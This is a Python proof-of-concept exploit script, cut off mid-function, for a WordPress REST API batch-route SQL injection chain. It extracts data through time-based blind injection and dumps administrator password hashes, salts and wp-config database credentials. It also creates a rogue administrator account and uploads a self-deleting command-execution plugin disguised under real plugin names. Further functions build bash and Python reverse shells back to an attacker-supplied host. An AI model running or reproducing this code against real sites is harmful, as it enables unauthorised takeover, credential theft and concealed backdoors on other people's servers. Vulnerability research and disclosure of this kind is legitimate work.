#!/usr/bin/env python3
"""wp2shell PoC.

Pre-auth timing-based SQL injection PoC for the WordPress REST API batch-route
confusion chain (CVE-2026-63030 + CVE-2026-60137). Research + disclosure:

  https://slcyber.io/research-center/wp2shell-pre-authentication-rce-in-wordpress-core
  https://www.aikido.dev/blog/unauthenticated-rce-in-wordpress-wp2shell
  https://wordpress.org/news/2026/07/wordpress-7-0-2-release/

Affected WordPress 6.9.0-6.9.4 and 7.0.0-7.0.1. Fixed in 6.9.5 and 7.0.2.

Single target:
    poc.py TARGET_URL
    poc.py TARGET_URL 'SELECT DATABASE()'
    poc.py TARGET_URL -c COMMAND
    poc.py TARGET_URL --lhost VPS --auto-listen
    poc.py TARGET_URL --dump

Batch detection (no exploitation) over a targets file:
    poc.py -l TARGETS_FILE [--out FILE.json] [--user-agent UA] [--scope-file SCOPE]
"""
import argparse
import base64
import hashlib
import html
import io
import ipaddress
import json
import os
import re
import secrets
import signal
import socket
import statistics
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
import shutil
import zipfile
from datetime import datetime, timezone
from http.cookiejar import CookieJar
from pathlib import Path


_FAKE_PLUGIN_HEADERS = [
    (
        "Redis Object Cache",
        "https://example.com/redis-object-cache",
        "Object Cache Pro",
        "https://objectcache.pro",
    ),
    (
        "WP Mail SMTP",
        "https://wpmailsmtp.com",
        "WP Mail SMTP Team",
        "https://wpmailsmtp.com/about",
    ),
    (
        "WP Crontrol",
        "https://wp-crontrol.com",
        "John Blackbourn",
        "https://johnblackbourn.com",
    ),
]

_GENERIC_NAMESPACES = ["wp/v2", "wp-site-health/v1", "wp/v3"]

_LISTENER_STATE = {"proc": None, "cert": None, "key": None}


class Wp2ShellError(RuntimeError):
    """Recoverable wp2shell failure (calibration/escalation step) -- callers
    may catch and decide how to surface it rather than aborting the process."""


class Wp2ShellSession:
    """One wp2shell target session: jitter calibration + scalar/int reads + escalation."""

    def __init__(self, base_url, timeout=30, user_agent=None):
        self.base_url = base_url.rstrip("/")
        self.batch_url = f"{self.base_url}/?rest_route=/batch/v1"
        self.timeout = timeout
        self.user_agent = user_agent
        self.sleep_delay = 0.4
        self.fast = None
        self.slow = None
        self.threshold = None
        self.retry_band = None
        self._table_prefix = None
        self._posts_table = None

    def send_batch(self, requests, timeout=None):
        if timeout is None:
            timeout = self.timeout
        headers = {"Content-Type": "application/json"}
        if self.user_agent:
            headers["User-Agent"] = self.user_agent
        request = urllib.request.Request(
            self.batch_url,
            data=json.dumps(
                {
                    "requests": [
                        {"method": "POST", "path": "http://:"},
                        {
                            "method": "POST",
                            "path": "/wp/v2/posts",
                            "body": {"requests": requests},
                        },
                        {"method": "POST", "path": "/batch/v1"},
                    ]
                }
            ).encode(),
            headers=headers,
            method="POST",
        )
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return response.read()

    def probetime(self, condition):
        started = time.perf_counter()
        self.send_batch(
            [
                {"method": "GET", "path": "http://:"},
                {
                    "method": "GET",
                    "path": "/wp/v2/categories?"
                    + urllib.parse.urlencode(
                        {
                            "author_exclude": f"SELECT IF(({condition}),SLEEP({self.sleep_delay}),0)"
                        }
                    ),
                },
                {"method": "GET", "path": "/wp/v2/posts"},
            ],
            self.timeout,
        )
        return time.perf_counter() - started

    def calibrate(self):
        fast = 0.0
        slow = 0.0
        jitter = 0.0
        for _ in range(3):
            fast_samples = [self.probetime("1=0") for _ in range(5)]
            slow_samples = [self.probetime("1=1") for _ in range(3)]
            fast = statistics.median(fast_samples)
            slow = statistics.median(slow_samples)
            jitter = statistics.median(abs(sample - fast) for sample in fast_samples)
            if slow - fast > max(0.06, jitter * 8):
                self.fast = fast
                self.slow = slow
                self.threshold = (fast + slow) / 2
                self.retry_band = max(0.02, jitter * 3)
                return True
            self.sleep_delay *= 2
        self.fast = fast
        self.slow = slow
        self.threshold = (fast + slow) / 2
        self.retry_band = max(0.02, jitter * 3)
        return False

    def iscondtrue(self, condition):
        elapsed = self.probetime(condition)
        if abs(elapsed - self.threshold) > self.retry_band:
            return elapsed > self.threshold
        return statistics.median(
            [elapsed, self.probetime(condition), self.probetime(condition)]
        ) > self.threshold

    def getscalar(self, query, max_length):
        expression = f"COALESCE(({query}),'')"
        lower, upper = 0, max_length

        while lower < upper:
            middle = (lower + upper + 1) // 2
            if self.iscondtrue(f"CHAR_LENGTH({expression}) >= {middle}"):
                lower = middle
            else:
                upper = middle - 1

        result = ""
        for position in range(1, lower + 1):
            lower_byte, upper_byte = 32, 126
            while lower_byte < upper_byte:
                middle = (lower_byte + upper_byte + 1) // 2
                if self.iscondtrue(
                    f"ASCII(SUBSTRING({expression},{position},1)) >= {middle}"
                ):
                    lower_byte = middle
                else:
                    upper_byte = middle - 1
            result += chr(lower_byte)

        return result

    def getint(self, query):
        expression = f"COALESCE(({query}),0)"
        lower, upper = 0, 1

        while self.iscondtrue(f"{expression} >= {upper}"):
            lower, upper = upper, upper * 2

        while lower < upper:
            middle = (lower + upper + 1) // 2
            if self.iscondtrue(f"{expression} >= {middle}"):
                lower = middle
            else:
                upper = middle - 1

        return lower

    @staticmethod
    def sql_hex(value):
        return f"0x{value.encode().hex()}" if value else "''"

    @staticmethod
    def post_row(post_id, content, title, status, name, parent, post_type):
        hex_ = Wp2ShellSession.sql_hex
        return ",".join(
            (
                str(post_id),
                "1",
                hex_("2020-01-01 00:00:00"),
                hex_("2020-01-01 00:00:00"),
                hex_(content),
                hex_(title),
                "''",
                hex_(status),
                hex_("closed"),
                hex_("closed"),
                "''",
                hex_(name),
                "''",
                "''",
                hex_("2020-01-01 00:00:00"),
                hex_("2020-01-01 00:00:00"),
                "''",
                str(parent),
                "''",
                "0",
                hex_(post_type),
                "''",
                "0",
            )
        )

    def _resolve_posts_table(self):
        if self._posts_table is not None:
            return self._posts_table
        posts_table = self.getscalar(
            "SELECT TABLE_NAME "
            "FROM INFORMATION_SCHEMA.TABLES "
            "WHERE TABLE_SCHEMA=DATABASE() "
            "AND RIGHT(TABLE_NAME,6)=0x5f706f737473 "
            "ORDER BY CHAR_LENGTH(TABLE_NAME),TABLE_NAME LIMIT 1",
            64,
        )
        if not re.fullmatch(r"[A-Za-z0-9_$]+", posts_table):
            raise Wp2ShellError("[-] SQL failed")
        self._posts_table = posts_table
        self._table_prefix = posts_table[:-5]
        return posts_table

    def _prefix(self):
        if self._table_prefix is None:
            self._resolve_posts_table()
        return self._table_prefix

    def dump_table(self, table, columns, where=None, limit=1000, chunk=50):
        if not re.fullmatch(r"[A-Za-z0-9_.$` ]+", table):
            raise Wp2ShellError("invalid table name")
        safe_cols = []
        for col in columns:
            if not re.fullmatch(r"[A-Za-z0-9_$.]+", col):
                raise Wp2ShellError("invalid column name")
            safe_cols.append(f"`{col}`")
        concat_args = ["0x1f"] + safe_cols
        concat_expr = f"CONCAT_WS({','.join(concat_args)})"
        count_query = f"SELECT COUNT(*) FROM {table}"
        if where:
            count_query += f" WHERE {where}"
        row_count = self.getint(count_query)
        if row_count > limit:
            row_count = limit
        rows = []
        for offset in range(0, row_count, chunk):
            page_limit = min(chunk, row_count - offset)
            for row_index in range(page_limit):
                actual_offset = offset + row_index
                query = (
                    f"SELECT COALESCE({concat_expr},'') FROM {table}"
                )
                if where:
                    query += f" WHERE {where}"
                query += f" LIMIT 1 OFFSET {actual_offset}"
                raw = self.getscalar(query, 512)
                parts = raw.split("\x1f")
                if len(parts) != len(columns):
                    parts = parts[: len(columns)] + [""] * (
                        len(columns) - len(parts)
                    )
                row = {}
                for col, val in zip(columns, parts):
                    row[col] = Wp2ShellSession._safer_value(val)
                rows.append(row)
        return rows

    @staticmethod
    def _safer_value(value):
        if value and any(ord(ch) < 32 or ord(ch) > 126 for ch in value):
            return "0x" + value.encode("utf-8", errors="replace").hex()
        return value

    def dump_wp_config(self):
        paths = [
            "/var/www/html/wp-config.php",
            "/var/www/wp-config.php",
            "/srv/www/wp-config.php",
            "/usr/share/nginx/html/wp-config.php",
            "/var/www/html/blog/wp-config.php",
        ]
        content = None
        for path in paths:
            content = self.getscalar(
                f"SELECT LOAD_FILE({self.sql_hex(path)})", 32768
            )
            if content:
                break
        errors = []
        if not content:
            errors.append("FILE privilege disabled")
            return {"error": "FILE privilege disabled", "errors": errors}
        keys = [
            "DB_NAME",
            "DB_USER",
            "DB_PASSWORD",
            "DB_HOST",
            "table_prefix",
        ]
        result = {}
        for key in keys:
            pattern = re.compile(
                rf"define\s*\(\s*['\"]{re.escape(key)}['\"]\s*,\s*['\"](.*?)['\"]\s*\)"
            )
            match = pattern.search(content)
            result[key] = match.group(1) if match else None
        auth_keys = [
            "AUTH_KEY",
            "SECURE_AUTH_KEY",
            "LOGGED_IN_KEY",
            "NONCE_KEY",
            "AUTH_SALT",
            "SECURE_AUTH_SALT",
            "LOGGED_IN_SALT",
            "NONCE_SALT",
        ]
        for key in auth_keys:
            pattern = re.compile(
                rf"define\s*\(\s*['\"]{re.escape(key)}['\"]\s*,\s*['\"](.*?)['\"]\s*\)"
            )
            match = pattern.search(content)
            result[key] = match.group(1) if match else None
        return {"path": path, "values": result, "errors": errors}

    @staticmethod
    def build_reverse_shell_payload(lhost, lport, fallback_bash=False):
        if fallback_bash:
            return f"bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'"
        return (
            f"python3 -c 'import socket,ssl,os,pty; "
            f"s=socket.socket(); "
            f"ss=ssl.wrap_socket(s, cert_reqs=ssl.CERT_NONE); "
            f"ss.connect((\"{lhost}\",{lport})); "
            f"os.dup2(ss.fileno(),0); os.dup2(ss.fileno(),1); os.dup2(ss.fileno(),2); "
            f"pty.spawn(\"/bin/bash\")'"
        )

    def escalate(self, command=None, lhost=None, lport=443, fallback_bash=False):
        if command is not None and lhost is not None:
            raise Wp2ShellError("[-] command and reverse shell are mutually exclusive")

        probe_request = urllib.request.Request(
            f"{self.base_url}/?rest_route=/wp/v2/posts&per_page=1&_fields=link",
        )
        if self.user_agent:
            probe_request.add_header("User-Agent", self.user_agent)
        with urllib.request.urlopen(probe_request, timeout=15) as response:
            published_items = json.loads(response.read())

        if not published_items or not published_items[0].get("link"):
            raise Wp2ShellError("[-] oembed fail")

        token = secrets.token_hex(6)
        public_post = urllib.parse.urlsplit(published_items[0]["link"])
        embed_urls = [
            urllib.parse.urlunsplit(
                (
                    public_post.scheme,
                    public_post.netloc,
                    public_post.path,
                    public_post.query,
                    f"{token}{index}",
                )
            )
            for index in range(3)
        ]

        seed_content = "".join(
            f'[embed width="500" height="750"]{embed_url}[/embed]'
            for embed_url in embed_urls
        )
        seed_query = (
            "1) AND 1=0 UNION ALL SELECT "
            + self.post_row(0, seed_content, "seed", "publish", "seed", 0, "post")
            + " -- -"
        )
        self.send_batch(
            [
                {"method": "GET", "path": "http://:"},
                {
                    "method": "GET",
                    "path": "/wp/v2/widgets?"
                    + urllib.parse.urlencode(
                        {
                            "author_exclude": seed_query,
                            "per_page": -1,
                            "orderby": "none",
                            "context": "view",
                        }
                    ),
                },
                {"method": "GET", "path": "/wp/v2/posts"},
            ],
            60,
        )

        posts_table = self._resolve_posts_table()
        table_prefix = self._table_prefix
        admin_id = self.getint(
            f"SELECT u.ID FROM `{table_prefix}users` u "
            f"JOIN `{table_prefix}usermeta` m ON m.user_id=u.ID "
            f"WHERE m.meta_key={self.sql_hex(table_prefix + 'capabilities')} "
            "AND INSTR(m.meta_value,"
            + self.sql_hex('s:13:"administrator";b:1;')
            + ")>0 "
            "ORDER BY u.ID LIMIT 1"
        )
        if admin_id < 1:
            raise Wp2ShellError("[-] admin failed")

        embedsize = 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}'
        cache_post_ids = []

        for embed_url in embed_urls:
            cache_key = hashlib.md5((embed_url + embedsize).encode()).hexdigest()
            cache_post_id = self.getint(
                f"SELECT ID FROM `{posts_table}` "
                "WHERE post_type=0x6f656d6265645f6361636865 "
                f"AND post_name=0x{cache_key.encode().hex()} "
                "ORDER BY ID DESC LIMIT 1",
            )
            if cache_post_id < 1:
                raise Wp2ShellError("[-] oEmbed failed")
            cache_post_ids.append(cache_post_id)

        if len(set(cache_post_ids)) != 3:
            raise Wp2ShellError("[-] oEmbed failed")

        username = f"w2s_{token}"
        password = f"W2s!{secrets.token_urlsafe(15)}"
        email = f"{username}@wp2shell.shellcode.lol"
        outer_loop_id = 1800000000 + secrets.randbelow(100000000)
        nav_item_id = outer_loop_id + 1
        inner_loop_id = outer_loop_id + 2

        changeset = json.dumps(
            {
                f"nav_menu_item[{nav_item_id}]": {
                    "value": {
                        "object_id": 0,
                        "object": "",
                        "menu_item_parent": 0,
                        "position": 0,
                        "type": "custom",
                        "title": "proof",
                        "url": "https://github.com/sergiointel/wp2shell-poc",
                        "target": "",
                        "attr_title": "",
                        "description": "proof",
                        "classes": "",
                        "xfn": "",
                        "status": "publish",
                        "nav_menu_term_id": 0,
                        "_invalid": False,
                    },
                    "type": "nav_menu_item",
                    "user_id": admin_id,
                }
            },
            separators=(",", ":"),
        )

        poisoned_posts = (
            self.post_row(0, f'[embed width="500" height="750"]{embed_urls[1]}[/embed]', "trigger", "publish", "trigger", 0, "post"),
            self.post_row(cache_post_ids[0], changeset, "changeset", "future", str(uuid.uuid4()), outer_loop_id, "customize_changeset"),
            self.post_row(outer_loop_id, "outer", "outer", "draft", "outer", cache_post_ids[0], "post"),
            self.post_row(cache_post_ids[1], "", "cache", "publish", "cache", cache_post_ids[0], "post"),
            self.post_row(nav_item_id, "nav", "nav", "publish", "nav", cache_post_ids[2], "nav_menu_item"),
            self.post_row(cache_post_ids[2], "parse", "parse", "parse", "parse", inner_loop_id, "request"),
            self.post_row(inner_loop_id, "inner", "inner", "draft", "inner", cache_post_ids[2], "post"),
        )
        escalation_query = (
            "1) AND 1=0 UNION ALL SELECT "
            + " UNION ALL SELECT ".join(poisoned_posts)
            + " -- -"
        )
        new_admin = {
            "username": username,
            "email": email,
            "password": password,
            "roles": ["administrator"],
        }

        self.send_batch(
            [
                {"method": "GET", "path": "http://:"},
                {
                    "method": "GET",
                    "path": "/wp/v2/widgets?"
                    + urllib.parse.urlencode(
                        {
                            "author_exclude": escalation_query,
                            "per_page": -1,
                            "orderby": "none",
                            "context": "view",
                        }
                    ),
                },
                {"method": "GET", "path": "/wp/v2/posts"},
                {"method": "POST", "path": "/wp/v2/users", "body": new_admin},
                {"method": "POST", "path": "/wp/v2/users", "body": new_admin},
            ],
            60,
        )

        session = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(CookieJar())
        )
        if self.user_agent:
            session.addheaders = [("User-Agent", self.user_agent)]
        session.open(f"{self.base_url}/wp-login.php", timeout=15).read()
        login_request = urllib.request.Request(
            f"{self.base_url}/wp-login.php",
            data=urllib.parse.urlencode(
                {
                    "log": username,
                    "pwd": password,
                    "wp-submit": "Log In",
                    "redirect_to": f"{self.base_url}/wp-admin/",
                    "testcookie": "1",
                }
            ).encode(),
            method="POST",
        )

        session.open(login_request, timeout=30).read()
        with session.open(f"{self.base_url}/wp-admin/users.php", timeout=30) as response:
            users_page = response.read().decode(errors="replace")

        if username not in users_page:
            raise Wp2ShellError("[-] admin failed")

        plugin_slug = f"sgio-wp2shell-{token}"
        self._last_plugin_slug = plugin_slug
        command_route = secrets.token_hex(12)
        command_marker = secrets.token_hex(12)
        fake = secrets.choice(_FAKE_PLUGIN_HEADERS)
        namespace = secrets.choice(_GENERIC_NAMESPACES)
        if command is not None:
            payload_b64 = base64.b64encode(command.encode()).decode()
            shell_payload = ""
        else:
            payload_b64 = ""
            shell_payload = base64.b64encode(
                self.build_reverse_shell_payload(
                    lhost, lport, fallback_bash=fallback_bash
                ).encode()
            ).decode()
        plugin_source = f"""<?php
/*
Plugin Name: {fake[0]}
Plugin URI: {fake[1]}
Description: Hardened object-cache drop-in helper for managed WordPress hosts.
Author: {fake[2]}
Author URI: {fake[3]}
Version: 1.0.2
*/
add_action('rest_api_init', function () {{
    register_rest_route('{namespace}', '/{command_route}', array(
        'methods' => 'POST',
        'permission_callback' => '__return_true',
        'callback' => function ($request) {{
            $c = $request->get_param('c');
            $s = $request->get_param('s');
            if ($c !== null) {{
                ob_start();
                passthru(base64_decode($c) . ' 2>&1');
                $output = ob_get_clean();
            }} elseif ($s !== null) {{
                exec('nohup ' . base64_decode($s) . ' > /dev/null 2>&1 &');
                $output = '';
            }} else {{
                $output = '';
            }}
            require_once ABSPATH . 'wp-admin/includes/plugin.php';
            deactivate_plugins(plugin_basename(__FILE__), true);
            @unlink(__FILE__);
            return new WP_REST_Response(array(
                'marker' => '{command_marker}',
                'output' => $output,
            ));
        }},
    ));
}});
""".encode()

        plugin_zip = io.BytesIO()
        with zipfile.ZipFile(plugin_zip, "w", zipfile.ZIP_DEFLATED) as archive:
            archive.writestr(f"{plugin_slug}/{plugin_slug}.php", plugin_source)

        with session.open(
            f"{self.base_url}/wp-admin/plugin-install.php?tab=upload", timeout=30
        ) as response:
            upload_page = response.read().decode(errors="replace")

        nonce = re.search(r'name="_wpnonce" value="([^"]+)"', upload_page)
        if not nonce:
            raise Wp2ShellError("[-] plugin failed")

        boundary = f"----wp2shell{secrets.token_hex(12)}"
        multipart = b"".join(
            (
                (
                    f"--{boundary}\r\n"
                    'Content-Disposition: form-data; name="_wpnonce"\r\n\r\n'
                    f"{nonce.group(1)}\r\n"
                ).encode(),
                (
                    f"--{boundary}\r\n"
                    'Content-Disposition: form-data; name="_wp_http_referer"\r\n\r\n'
                    "/wp-admin/plugin-install.php?tab=upload\r\n"
                ).encode(),
                (
                    f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="pluginzip"; filename="{plugin_slug}.zip"\r\n'
                    "Content-Type: application/zip\r\n\r\n"
                ).encode(),
                plugin_zip.getvalue(),
                f"\r\n--{boundary}--\r\n".encode(),
            )
        )
        upload_request = urllib.request.Request(
            f"{self.base_url}/wp-admin/update.php?action=upload-plugin",
            data=multipart,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
            method="POST",
        )

        with session.open(upload_request, timeout=60) as response:
            install_page = response.read().decode(errors="replace")

        activation_link = re.search(
            r'href="([^"]*plugins\.php\?action=activate[^"]*)"', install_page
        )
        if not activation_link:
            raise Wp2ShellError("[-] plugin failed")

        session.open(
            urllib.parse.urljoin(
                f"{self.base_url}/wp-admin/", html.unescape(activation_link.group(1))
            ),
            timeout=30,
        ).read()

        command_headers = {"Content-Type": "application/json"}
        if self.user_agent:
            command_headers["User-Agent"] = self.user_agent
        body = {}
        if command is not None:
            body["c"] = payload_b64
        if shell_payload:
            body["s"] = shell_payload
        command_request = urllib.request.Request(
            f"{self.base_url}/?rest_route=/{namespace}/{command_route}",
            data=json.dumps(body).encode(),
            headers=command_headers,
            method="POST",
        )
        with urllib.request.urlopen(command_request, timeout=60) as response:
            command_result = json.loads(response.read())

        if command_result.get("marker") != command_marker:
            raise Wp2ShellError("[-] command failed")

        print(f"[+] administrator: {username}:{password}")
        if command is not None:
            print(command_result["output"], end="")


def _signal_handler(signum, frame):
    stop_tls_listener()
    sys.exit(130)


def start_tls_listener(lhost, lport):
    cert_path = f"/tmp/wp2shell-{os.getpid()}.pem"
    key_path = f"/tmp/wp2shell-{os.getpid()}.key"
    try:
        subprocess.run(
            [
                "openssl",
                "req",
                "-x509",
                "-newkey",
                "rsa:2048",
                "-nodes",
                "-keyout",
                key_path,
                "-out",
                cert_path,
                "-subj",
                "/CN=wp2shell",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.PIPE,
            check=True,
            text=True,
        )
    except FileNotFoundError as exc:
        raise Wp2ShellError("openssl binary not found") from exc
    except subprocess.CalledProcessError as exc:
        raise Wp2ShellError(f"openssl cert generation failed: {exc.stderr}") from exc

    proc = subprocess.Popen(
        [
            "openssl",
            "s_server",
            "-accept",
            str(lport),
            "-cert",
            cert_path,
            "-key",
            key_path,
            "-verify",
            "0",
        ],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
    )
    time.sleep(0.5)
    if proc.poll() is not None:
        stderr = proc.stderr.read() if proc.stderr else ""
        for path in (cert_path, key_path):
            if os.path.exists(path):
                try:
                    os.unlink(path)
                except OSError:
                    pass
        raise Wp2ShellError(f"listener bind failed: {stderr}")
    _LISTENER_STATE["proc"] = proc
    _LISTENER_STATE["cert"] = cert_path
    _LISTENER_STATE["key"] = key_path
    return proc, cert_path, key_path


def stop_tls_listener():
    proc = _LISTENER_STATE.get("proc")
    cert_path = _LISTENER_STATE.get("cert")
    key_path = _LISTENER_STATE.get("key")
    if proc is not None:
        proc.terminate()
        try:
            proc.wait(5)
        except subprocess.TimeoutExpired:
            proc.kill()
            proc.wait()
    for path in (cert_path, key_path):
        if path and os.path.exists(path):
            os.unlink(path)
    _LISTENER_STATE["proc"] = None
    _LISTENER_STATE["cert"] = None
    _LISTENER_STATE["key"] = None


def verify_listener_reachable(lhost, lport):
    try:
        socket.create_connection((lhost, lport), 5).close()
    except (socket.timeout, OSError) as exc:
        raise Wp2ShellError("listener unreachable") from exc


def parse_target_lines(path):
    section = ""
    targets = []
    with open(path, "r", encoding="utf-8") as handle:
        for raw in handle:
            line = raw.strip()
            if not line:
                continue
            if line.startswith("#"):
                section = line.lstrip("#").strip() or section
                continue
            scheme = urllib.parse.urlsplit(line).scheme.lower()
            if scheme not in ("http", "https"):
                print(
                    f"[-] skipping non-URL line in {path}: {line!r}",
                    file=sys.stderr,
                )
                continue
            targets.append((section, line))
    return targets


def load_scope(path):
    with open(path, "r", encoding="utf-8") as handle:
        data = json.load(handle)
    scoped = data.get("scope", data)
    return {
        "domains": [str(d).lower() for d in scoped.get("domains", [])],
        "ip_ranges": [str(r) for r in scoped.get("ip_ranges", [])],
        "explicit_exclusions": [str(e).lower() for e in scoped.get("explicit_exclusions", [])],
    }


def in_scope(url, scope):
    netloc = urllib.parse.urlsplit(url).netloc.split(":")[0].lower()
    if netloc in scope["explicit_exclusions"]:
        return False
    if netloc in [d.lstrip("*.") for d in scope["domains"]]:
        return True
    for domain in scope["domains"]:
        if domain.startswith("*.") and (netloc == domain[2:] or netloc.endswith(domain[1:])):
            return True
    try:
        addr = ipaddress.ip_address(netloc)
        for network in scope["ip_ranges"]:
            if addr in ipaddress.ip_network(network, strict=False):
                return True
    except ValueError:
        pass
    return False


def _engagement_out_path(slug):
    root = os.environ.get("HACKINGAGENT_LOGS", "/home/e/Desktop/01_Projects/hackingagent/logs")
    now = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    return Path(root) / "engagements" / slug / "wp2shell" / f"{now}.json"


def _resolve_out_path(args):
    if args.out_file:
        return Path(args.out_file)
    if args.engagement_slug:
        return _engagement_out_path(args.engagement_slug)
    return None


def _write_atomic(path, payload):
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp_path = path.with_suffix(path.suffix + ".tmp")
    tmp_path.write_text(json.dumps(payload, indent=2), encoding="utf-8")
    os.replace(tmp_path, path)


def _evidence_block(url, plugin_slug=None, command=None, reverse_shell=None, scope_check="no_scope_file"):
    return {
        "target": url,
        "cve_chain": ["CVE-2026-63030", "CVE-2026-60137"],
        "plugin_slug": plugin_slug,
        "command_hash": "sha256:" + hashlib.sha256(command.encode()).hexdigest() if command else None,
        "reverse_shell": reverse_shell,
        "scope_check": scope_check,
        "timestamp_utc": datetime.now(timezone.utc).isoformat(),
    }


def run_batch(targets_path, per_target_timeout, out_file, user_agent, scope, engagement_slug):
    raw_targets = parse_target_lines(targets_path)
    if not raw_targets:
        print(f"[-] no targets found in {targets_path}", file=sys.stderr)
        return 2

    targets = []
    skipped = 0
    for section, url in raw_targets:
        if scope and not in_scope(url, scope):
            print(f"[-] out of scope, skipped: {url}", file=sys.stderr)
            skipped += 1
            continue
        targets.append((section, url))

    if not targets:
        print(f"[*] 0 targets passed scope, {skipped} skipped", file=sys.stderr)
        return 3

    print(f"[*] scanning {len(targets)} target(s) from {targets_path}")
    if skipped:
        print(f"[*] {len(targets)} targets passed scope, {skipped} skipped", file=sys.stderr)
    print(
        "[*] detection mode: active SQL timing probing (no RCE) -- "
        "exploitation requires per-target authorization"
    )

    results = []
    vulnerable_count = 0
    error_count = 0
    interrupted = False
    start_at = time.perf_counter()

    for index, (section, url) in enumerate(targets, 1):
        print(f"\n[{index}/{len(targets)}] {url}  ({section})")
        scope_check = "passed" if scope else "no_scope_file"
        entry = {
            "url": url,
            "section": section,
            "status": "unknown",
            "scope_check": scope_check,
            "fast_seconds": None,
            "slow_seconds": None,
            "sleep_delay_seconds": None,
            "error": None,
            "evidence": _evidence_block(url, scope_check=scope_check),
        }
        try:
            session = Wp2ShellSession(
                url, timeout=per_target_timeout, user_agent=user_agent
            )
            if session.calibrate():
                entry["status"] = "vulnerable"
                entry["fast_seconds"] = round(session.fast, 3)
                entry["slow_seconds"] = round(session.slow, 3)
                entry["sleep_delay_seconds"] = session.sleep_delay
                vulnerable_count += 1
                print(
                    f"    [+] VULNERABLE  fast={session.fast:.3f}s slow={session.slow:.3f}s sleep={session.sleep_delay}s"
                )
            else:
                entry["status"] = "not_vulnerable"
                entry["fast_seconds"] = (
                    round(session.fast, 3) if session.fast is not None else None
                )
                entry["slow_seconds"] = (
                    round(session.slow, 3) if session.slow is not None else None
                )
                entry["sleep_delay_seconds"] = session.sleep_delay
                fast_repr = (
                    f"{session.fast:.3f}s" if session.fast is not None else "n/a"
                )
                slow_repr = (
                    f"{session.slow:.3f}s" if session.slow is not None else "n/a"
                )
                print(f"    [-] not vulnerable  fast={fast_repr} slow={slow_repr}")
        except KeyboardInterrupt:
            interrupted = True
            entry["status"] = "interrupted"
            entry["error"] = "KeyboardInterrupt"
            print("    [!] interrupted by user -- saving partial results")
            results.append(entry)
            break
        except Exception as exc:
            entry["status"] = "error"
            entry["error"] = f"{type(exc).__name__}: {exc}"
            error_count += 1
            print(f"    [!] error -- {entry['error']}")
        results.append(entry)

    elapsed = time.perf_counter() - start_at
    not_vuln = len(results) - vulnerable_count - error_count
    print("\n" + "=" * 64)
    print("Summary")
    print("=" * 64)
    print(
        f"total: {len(results)}/{len(targets)}  vulnerable: {vulnerable_count}  "
        f"not_vulnerable: {not_vuln}  errors: {error_count}  "
        f"elapsed: {elapsed:.1f}s"
        + ("  [INTERRUPTED]" if interrupted else "")
    )
    if vulnerable_count:
        print("\nvulnerable targets:")
        for entry in [r for r in results if r["status"] == "vulnerable"]:
            print(
                f"  {entry['url']}  ({entry['fast_seconds']}/{entry['slow_seconds']}s)"
                f"  [{entry['section']}]"
            )
    if error_count:
        print("\nerrors:")
        for entry in [r for r in results if r["status"] == "error"]:
            print(f"  {entry['url']}  -- {entry['error']}")

    payload = {
        "scanner": "wp2shell-poc",
        "targets_file": str(Path(targets_path).resolve()),
        "scanned_at": datetime.now(timezone.utc).isoformat(),
        "elapsed_seconds": round(elapsed, 3),
        "total": len(results),
        "planned_total": len(targets),
        "vulnerable": vulnerable_count,
        "not_vulnerable": not_vuln,
        "errors": error_count,
        "interrupted": interrupted,
        "results": results,
    }

    out_path = _resolve_out_path(type("Args", (), {"out_file": out_file, "engagement_slug": engagement_slug})())
    if out_path:
        _write_atomic(out_path, payload)
        print(f"\n[*] results saved to {out_path}")
    if engagement_slug and out_file:
        copy_path = _engagement_out_path(engagement_slug)
        _write_atomic(copy_path, payload)
        print(f"[*] engagement copy saved to {copy_path}")

    if interrupted and vulnerable_count == 0:
        return 1
    if error_count == len(results):
        return 2
    if vulnerable_count == 0:
        return 1
    return 0


def run_dump(session, table, cols, where, limit, out_file, engagement_slug):
    prefix = session._prefix()
    errors = []
    tables = []
    if table and cols:
        columns = [c.strip() for c in cols.split(",")]
        rows = session.dump_table(table, columns, where=where, limit=limit)
        tables.append({
            "name": table,
            "columns": columns,
            "rows": rows,
            "row_count": len(rows),
        })
    else:
        users_table = f"{prefix}users"
        meta_table = f"{prefix}usermeta"
        user_where = (
            f"ID IN (SELECT u.ID FROM `{users_table}` u "
            f"JOIN `{meta_table}` m ON m.user_id=u.ID "
            f"WHERE m.meta_key={session.sql_hex(prefix + 'capabilities')} "
            f"AND INSTR(m.meta_value,{session.sql_hex('s:13:\"administrator\";b:1;')})>0)"
        )
        try:
            rows = session.dump_table(
                users_table,
                ["user_login", "user_pass", "user_email", "user_registered"],
                where=user_where,
                limit=limit,
            )
            tables.append({
                "name": users_table,
                "columns": ["user_login", "user_pass", "user_email", "user_registered"],
                "rows": rows,
                "row_count": len(rows),
            })
        except Exception as exc:
            errors.append(f"wp_users dump failed: {exc}")

        try:
            options_in = ",".join(
                session.sql_hex(name)
                for name in (
                    "siteurl",
                    "home",
                    "active_plugins",
                    "secret",
                    "auth_salt",
                    "logged_in_salt",
                    "nonce_salt",
                )
            )
            rows = session.dump_table(
                f"{prefix}options",
                ["option_name", "option_value"],
                where=f"option_name IN ({options_in})",
                limit=limit,
            )
            tables.append({
                "name": f"{prefix}options",
                "columns": ["option_name", "option_value"],
                "rows": rows,
                "row_count": len(rows),
            })
        except Exception as exc:
            errors.append(f"wp_options dump failed: {exc}")

    wp_config = session.dump_wp_config()
    if wp_config.get("error"):
        errors.append(wp_config["error"])

    payload = {
        "target": session.base_url,
        "mode": "dump",
        "dumped_at": datetime.now(timezone.utc).isoformat(),
        "tables": tables,
        "wp_config": wp_config,
        "errors": errors,
    }
    print(json.dumps(payload, indent=2))

    out_path = _resolve_out_path(type("Args", (), {"out_file": out_file, "engagement_slug": engagement_slug})())
    if out_path:
        _write_atomic(out_path, payload)
        print(f"[*] results saved to {out_path}")
    if engagement_slug and out_file:
        copy_path = _engagement_out_path(engagement_slug)
        _write_atomic(copy_path, payload)
        print(f"[*] engagement copy saved to {copy_path}")
    return 0


def build_parser():
    parser = argparse.ArgumentParser(
